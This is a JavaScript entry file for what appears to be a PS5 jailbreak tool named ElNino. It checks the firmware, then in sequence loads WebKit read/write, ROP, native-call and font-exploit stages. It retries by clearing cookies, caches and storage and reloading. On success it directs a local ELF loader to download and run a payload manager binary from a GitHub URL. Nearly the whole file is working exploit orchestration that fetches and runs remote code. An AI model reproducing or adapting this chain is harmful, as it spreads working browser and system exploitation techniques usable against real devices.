//#region Errors
window.onerror = function (message, source, line, column, error) {
  let msg = message;
  if (error && error.stack) { msg += `\n${error.stack}`; }
  else { msg += `\n@${source}:${line}:${column}`; }
  logger.error(msg);
  return true;
};
window.onunhandledrejection = function (event) {
  const err = event.reason;
  let msg = err && err.message ? err.message : String(err);
  if (err && err.stack) { msg += `\n${err.stack}`; }
  logger.error(msg);
};
//#endregion

//#region Retry manager
const MAX_ATTEMPTS = 30;
const RETRY_KEY = 'elnino_retry_state_v1';
const SALT_KEY = 'elnino_heap_salt_v1';

function read_retry_state() {
  try {
    const raw = localStorage.getItem(RETRY_KEY);
    if (!raw) return { attempts: 0, started: Date.now() };
    const st = JSON.parse(raw);
    if (typeof st.attempts !== 'number') st.attempts = 0;
    return st;
  } catch (e) { return { attempts: 0, started: Date.now() }; }
}
function write_retry_state(st) {
  try { localStorage.setItem(RETRY_KEY, JSON.stringify(st)); } catch (e) {}
}
function next_attempt() {
  const st = read_retry_state();
  st.attempts++;
  st.last = Date.now();
  write_retry_state(st);
  return st.attempts;
}
function reset_retry_state() {
  try { localStorage.removeItem(RETRY_KEY); } catch (e) {}
}
function get_salt() {
  try {
    let s = Number(localStorage.getItem(SALT_KEY));
    if (!Number.isFinite(s) || s <= 0) s = 1;
    return s;
  } catch (e) { return 1; }
}
function bump_salt() {
  try {
    let s = get_salt();
    s = (s % 7) + 1;
    localStorage.setItem(SALT_KEY, String(s));
  } catch (e) {}
}
function clear_browser_state() {
  try {
    if (typeof caches !== 'undefined') {
      caches.keys().then(keys => keys.forEach(k => caches.delete(k))).catch(() => {});
    }
  } catch (e) {}
  try { sessionStorage.clear(); } catch (e) {}
  try {
    document.cookie.split(';').forEach(c => {
      const eq = c.indexOf('=');
      const name = eq > -1 ? c.substr(0, eq).trim() : c.trim();
      document.cookie = name + '=;expires=Thu, 01 Jan 1970 00:00:00 GMT;path=/';
    });
  } catch (e) {}
}
function soft_reset_and_retry(reason) {
  const st = read_retry_state();
  if (st.attempts >= MAX_ATTEMPTS) {
    logger.error(`Retry limit reached (${MAX_ATTEMPTS}). Restart the PS5 and clear browser data.`);
    return false;
  }
  logger.info(`Attempt ${st.attempts + 1}/${MAX_ATTEMPTS} failed: ${reason}`);
  bump_salt();
  clear_browser_state();
  next_attempt();
  try {
    window.location.href = 'about:blank';
    setTimeout(() => { window.location.href = window.location.href; }, 500);
  } catch (e) {}
  setTimeout(() => { window.location.reload(); }, 800);
  return true;
}
//#endregion

//#region Loader
const LOAD_TIMEOUT_MS = 15000;
const CACHE_TAG = String(Date.now());
const CHAIN_BASE = (function () {
  const self = document.currentScript && document.currentScript.src;
  const m = self && self.match(/^(.*\/)src\/main\.js(?:\?.*)?$/);
  return m ? m[1] : '';
})();
function load_script(src) {
  if (CHAIN_BASE && src.indexOf('://') === -1) { src = CHAIN_BASE + src; }
  return new Promise((resolve, reject) => {
    const script = document.createElement('script');
    const timer = setTimeout(() => { cleanup(); reject(new Error(`Timeout loading script: ${src}`)); }, LOAD_TIMEOUT_MS);
    function cleanup() {
      clearTimeout(timer);
      script.onload = null;
      script.onerror = null;
      script.remove();
    }
    script.async = false;
    script.src = src.includes('?') ? src : `${src}?v=${CACHE_TAG}`;
    script.onload = () => { cleanup(); resolve(); };
    script.onerror = () => { cleanup(); reject(new Error(`Failed to load script: ${src}`)); };
    document.head.appendChild(script);
  });
}
//#endregion

//#region elfldr poll (10 s harde bovengrens)
const ELFLDR_URL = 'http://127.0.0.1:9021/';
const ELFLDR_MAX_WAIT_MS = 10000;
const ELFLDR_PROBE_TIMEOUT_MS = 800;

function sleep(ms) { return new Promise(resolve => setTimeout(resolve, ms)); }

async function probe_elfldr_once() {
  const ctrl = typeof AbortController === 'function' ? new AbortController() : null;
  const timer = setTimeout(() => { try { if (ctrl) ctrl.abort(); } catch (e) {} }, ELFLDR_PROBE_TIMEOUT_MS);
  try {
    await fetch(ELFLDR_URL + '?probe=' + Date.now(), {
      method: 'GET',
      mode: 'no-cors',
      cache: 'no-store',
      signal: ctrl ? ctrl.signal : undefined
    });
    clearTimeout(timer);
    return true;
  } catch (e) {
    clearTimeout(timer);
    return false;
  }
}

async function wait_for_elfldr(timeout_ms) {
  const start = Date.now();
  let attempts = 0;
  while (Date.now() - start < timeout_ms) {
    attempts++;
    if (await probe_elfldr_once()) {
      logger.info(`elfldr bereikbaar na ${Date.now() - start} ms (poging ${attempts})`);
      return true;
    }
    await sleep(100);
  }
  logger.info(`elfldr niet bereikbaar binnen ${timeout_ms} ms (${attempts} pogingen)`);
  return false;
}
//#endregion

//#region Bootstrap
async function main_once() {
  await load_script('src/core.js');
  logger.init();
  version.init();
  await load_script('src/firmware/supported.js');
  if (version.console !== 5) throw new Error(`Unsupported console ${version.console}`);
  const fw_supported = typeof SUPPORTED_FIRMWARES !== 'undefined' && SUPPORTED_FIRMWARES.indexOf(FW_VERSION) !== -1;
  show_firmware(FW_VERSION, fw_supported);
  if (!fw_supported) {
    const list = typeof SUPPORTED_FIRMWARES !== 'undefined' ? SUPPORTED_FIRMWARES.join(', ') : '(none)';
    logger.info(`Firmware ${FW_VERSION} is not supported by ElNino.`);
    logger.info(`Supported firmwares: ${list}.`);
    set_status('Unsupported firmware');
    return false;
  }
  logger.info(`Detected PS5 firmware ${FW_VERSION} — supported.`);
  await load_script(`src/firmware/offsets/${FW_VERSION}.js`);
  if (typeof OFFSETS === 'undefined' || OFFSETS.firmware !== FW_VERSION) {
    throw new Error(`Offsets do not match firmware ${FW_VERSION}`);
  }
  if (OFFSETS.calibrated === false) { logger.info(`offsets: placeholder values for ${FW_VERSION}`); }
  await load_script(`src/firmware/calibration/${FW_VERSION}.js`);
  if (typeof GEOMETRY === 'undefined' || GEOMETRY.firmware !== FW_VERSION) {
    throw new Error(`Calibration does not match firmware ${FW_VERSION}`);
  }
  if (!GEOMETRY.calibrated) { logger.info(`geometry: placeholder values for ${FW_VERSION}`); }
  await load_script('src/firmware/impl.js');
  window.__ELNINO_SALT = get_salt();
  await load_script('src/webkit/arw.js');
  const bootScript = /(?:\?|&)(?:full|debug|slow)=1\b/.test(window.location.search)
    ? 'src/native/boot.original.js'
    : 'src/native/boot.fast.js';
  await load_script(bootScript);
  await load_script('src/native/rop.js');
  await load_script('src/native/call.js');
  await load_script('src/native/arena.js');
  await load_script('src/userland.js');
  await load_script('src/webkit/fontranges-entry.js');
  const result = await fontranges_main();
  if (!result.ok) {
    logger.error(`verdict: ${result.verdict}`);
    return false;
  }
  show_success();
  logger.info(`pid = ${result.verdict}`);

  logger.info('');
  logger.info('=== Jailbreak geslaagd — wachten op elfldr (max 10 s) ===');
  const elfldr_ok = await wait_for_elfldr(ELFLDR_MAX_WAIT_MS);
  if (!elfldr_ok) {
    logger.error('elfldr niet bereikbaar binnen 10 s — autoload afgebroken.');
    return false;
  }
  try {
    const pmUrl = 'https://raw.githubusercontent.com/BreadJS/elnino/main/payloads/pldmgr_v0.6.6.elf';
    const dest = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(pmUrl);
    logger.info('=== Loading PS5 Payload Manager v0.6.6 now… ===');
    logger.info(`via elfldr: ${dest}`);
    window.location.href = dest;
  } catch (e) {
    logger.error(`pldmgr autoload: ${(e && e.message) || e}`);
    return false;
  }
  return true;
}

async function main() {
  const st = read_retry_state();
  if (st.attempts > 0 && st.attempts < MAX_ATTEMPTS) {
    logger.info(`Resuming retry: attempt ${st.attempts + 1}/${MAX_ATTEMPTS}`);
  }
  try {
    const ok = await main_once();
    if (ok) {
      reset_retry_state();
      return;
    }
    soft_reset_and_retry('chain returned failure');
  } catch (e) {
    logger.error((e && e.stack) || e);
    soft_reset_and_retry('exception during chain');
  }
}
//#endregion

//#region Firmware UI
function show_firmware(fw, supported) {
  try {
    const el = document.getElementById('fw-detect');
    if (!el) return;
    el.textContent = `PS5 firmware ${fw} — ${supported ? 'supported' : 'not supported'}`;
    el.classList.remove('fw-ok', 'fw-bad');
    el.classList.add(supported ? 'fw-ok' : 'fw-bad');
    el.hidden = false;
  } catch (ignore) {}
}
function set_status(text) {
  try { const t = document.getElementById('status-text'); if (t) t.textContent = text; } catch (ignore) {}
}
function show_success() {
  try {
    const el = document.getElementById('success-banner');
    if (el) {
      el.textContent = 'Jailbreak complete! ElNino rode the wave all the way in — your PS5 is yours now. Go have some fun.';
      el.hidden = false;
    }
    set_status('Jailbroken');
  } catch (ignore) {}
}
//#endregion

main().catch((error) => {
  logger.error((error && error.stack) || error);
  soft_reset_and_retry('top-level catch');
});